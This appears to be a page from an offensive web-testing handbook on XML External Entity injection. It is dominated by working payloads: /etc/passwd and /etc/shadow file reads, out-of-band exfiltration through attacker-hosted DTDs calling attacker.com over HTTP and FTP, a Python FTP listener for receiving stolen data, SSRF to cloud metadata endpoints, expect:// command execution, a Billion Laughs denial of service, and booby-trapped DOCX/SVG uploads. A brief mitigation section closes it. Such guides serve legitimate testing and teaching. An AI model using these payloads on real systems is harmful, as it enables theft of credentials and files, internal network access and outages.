# XML External Entity (XXE) Injection

> **OWASP Mapping:** WSTG-INPV-07 — Testing for XML Injection
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-611
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

XML External Entity (XXE) injection exploits the XML parser's ability to process external entity definitions. When an application parses XML input without disabling external entity resolution, an attacker can read arbitrary files, perform server-side request forgery, exfiltrate data out-of-band, and in some cases achieve remote code execution.

XXE was previously its own OWASP Top 10 category (A4:2017) and is now grouped under A05:2021 Security Misconfiguration because the root cause is a misconfigured XML parser that allows external entities. Despite this reclassification, XXE remains a high-impact vulnerability class found in any application that processes XML — including SOAP services, document uploads (DOCX, XLSX, SVG), SAML authentication, RSS feed parsers, and configuration file processors.

The attack surface is broader than most testers realize: any file format that uses XML internally (Office documents, SVG images, XHTML) can serve as an XXE delivery mechanism.

## Technical Deep-Dive

### XML Entity Fundamentals

XML supports several entity types, each with different exploitation potential:

```xml
<!-- Internal entity (defined inline) -->
<!DOCTYPE foo [
  <!ENTITY myentity "Hello World">
]>
<root>&myentity;</root>

<!-- External entity (references external resource) -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- Parameter entity (used within DTD, prefixed with %) -->
<!DOCTYPE foo [
  <!ENTITY % param SYSTEM "http://attacker.com/evil.dtd">
  %param;
]>
```

### Classic XXE for File Reading

**Basic file read:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
  <productId>&xxe;</productId>
</stockCheck>
```

**Windows file read:**

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root>&xxe;</root>
```

**Reading source code (PHP base64 wrapper to avoid XML parsing errors):**

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
]>
<root>&xxe;</root>
```

**Reading files with special characters (CDATA wrapping):**

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/fstab">
  <!ENTITY % start "<![CDATA[">
  <!ENTITY % end "]]>">
  <!ENTITY % dtd SYSTEM "http://attacker.com/cdata.dtd">
  %dtd;
]>
<root>&all;</root>
```

External DTD (cdata.dtd) hosted on attacker server:

```xml
<!ENTITY all "%start;%file;%end;">
```

### Blind XXE via Out-of-Band Exfiltration

When the application does not reflect entity values in responses, use OOB techniques.

**Step 1: Inject parameter entity pointing to attacker DTD:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">
  %xxe;
]>
<root>test</root>
```

**Step 2: Attacker-hosted DTD (xxe.dtd) for data exfiltration:**

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**Multi-line file exfiltration using FTP:**

```xml
<!ENTITY % file SYSTEM "file:///etc/shadow">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
%eval;
%exfil;
```

Set up an FTP server to receive the data:

```python
# xxe_ftp_server.py — simple FTP server for XXE exfiltration
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 21))
s.listen(1)
print("[*] Listening on port 21...")
while True:
    conn, addr = s.accept()
    conn.send(b"220 xxe-ftp\r\n")
    while True:
        data = conn.recv(1024)
        if not data:
            break
        print(f"[+] Received: {data.decode(errors='ignore')}")
        if data[:4] == b"USER":
            conn.send(b"331 OK\r\n")
        elif data[:4] == b"PASS":
            conn.send(b"230 OK\r\n")
        elif data[:4] == b"TYPE":
            conn.send(b"200 OK\r\n")
        elif data[:4] in [b"EPRT", b"PORT"]:
            conn.send(b"200 OK\r\n")
        elif data[:4] == b"RETR":
            conn.send(b"550 Not found\r\n")
        elif data[:3] == b"CWD":
            print(f"[EXFIL] {data.decode(errors='ignore').strip()}")
            conn.send(b"250 OK\r\n")
        else:
            conn.send(b"200 OK\r\n")
    conn.close()
```

### Error-Based XXE

Extract data through error messages when the parser reports detailed errors:

```xml
<!-- Attacker DTD that triggers an error containing file contents -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

The parser error message will include the contents of /etc/passwd as part of the invalid file path.

### XXE in Different Contexts

**SOAP services:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body>
    <getUser>
      <username>&xxe;</username>
    </getUser>
  </soapenv:Body>
</soapenv:Envelope>
```

**SVG upload:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

**DOCX/XLSX files (Office Open XML):**

```
# DOCX files are ZIP archives containing XML
# 1. Create or extract a .docx file
mkdir docx_exploit && cd docx_exploit
unzip legitimate.docx

# 2. Modify word/document.xml or [Content_Types].xml
# Inject XXE payload into the XML

# 3. Repack
zip -r exploit.docx . -x "*.DS_Store"

# Target files within DOCX:
# [Content_Types].xml
# word/document.xml
# word/_rels/document.xml.rels
```

**RSS/Atom feeds:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rss version="2.0">
  <channel>
    <title>&xxe;</title>
    <link>http://example.com</link>
    <item>
      <title>Test</title>
    </item>
  </channel>
</rss>
```

**SAML responses:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
    <saml:Subject>
      <saml:NameID>&xxe;</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### XXE for SSRF

Use XXE to reach internal services:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>

<!-- Internal port scanning -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://192.168.1.1:22/">
]>
<root>&xxe;</root>

<!-- Internal API access -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-api:8080/admin/users">
]>
<root>&xxe;</root>
```

### XXE to RCE

**PHP expect wrapper (if expect extension is loaded):**

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<root>&xxe;</root>
```

**PHP input wrapper for code execution:**

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://input">
]>
<root>&xxe;</root>

<!-- POST body contains PHP code -->
```

### XXE Denial of Service (Billion Laughs)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<root>&lol9;</root>
```

This exponential expansion creates ~3 GB of data in memory from a few hundred bytes of input.

### Parser-Specific Behaviors

| Parser / Language | External Entities Default | Notes |
|-------------------|--------------------------|-------|
| Java SAX/DOM | Enabled | Must explicitly disable |
| Java JAXB | Enabled | Unmarshaller vulnerable by default |
| PHP libxml (< 2.9) | Enabled | LIBXML_NOENT flag dangerous |
| PHP libxml (>= 2.9) | Disabled | But can be re-enabled |
| .NET XmlDocument | Enabled (older .NET) | .NET 4.5.2+ disabled by default |
| .NET XmlReader | Disabled | Safe by default |
| Python lxml | Disabled | resolve_entities=True enables |
| Python xml.etree | Disabled | Generally safe |
| Ruby REXML | Disabled | entity_expansion_limit applies |

### Burp Suite Methodology

1. **Scanner XXE checks:** Burp Scanner automatically inserts XXE payloads into XML-accepting endpoints and monitors for file content or Collaborator interactions.
2. **Collaborator for blind XXE:** Manually insert parameter entities pointing to Collaborator for endpoints not covered by Scanner.
3. **Content-Type manipulation:** Change `Content-Type: application/json` to `Content-Type: application/xml` or `text/xml` and submit XML body — some frameworks process both.
4. **File upload testing:** Upload SVG, DOCX, XLSX files containing XXE payloads.

## Detection & Mitigation Awareness

**What stops XXE:**

- Disable external entity processing in the XML parser (the definitive fix)
- Disable DTD processing entirely when not needed
- Use less complex data formats (JSON) where XML is not required
- Input validation cannot reliably prevent XXE — parser configuration is the correct approach

**Detection indicators:**

- XML parsing errors in application logs mentioning external entities
- Outbound HTTP/FTP/DNS requests from the XML parser process
- File access attempts by the web application process to sensitive paths
- Unusually large memory consumption (Billion Laughs)

## Cross-References

- [SAML Attacks](../04-authentication-attacks/saml-attacks.md) — XXE within SAML authentication flows
- [SSRF](ssrf.md) — XXE as an SSRF vector through external entity URL resolution
- [File Upload Attacks](file-upload.md) — XXE via SVG/DOCX uploads

## References

- OWASP Testing Guide: WSTG-INPV-07
- OWASP XXE Prevention Cheat Sheet
- PortSwigger Web Security Academy: XXE
- "Blind XXE via Out-of-Band" — PortSwigger Research
- XXEinjector Tool: https://github.com/enjoiz/XXEinjector
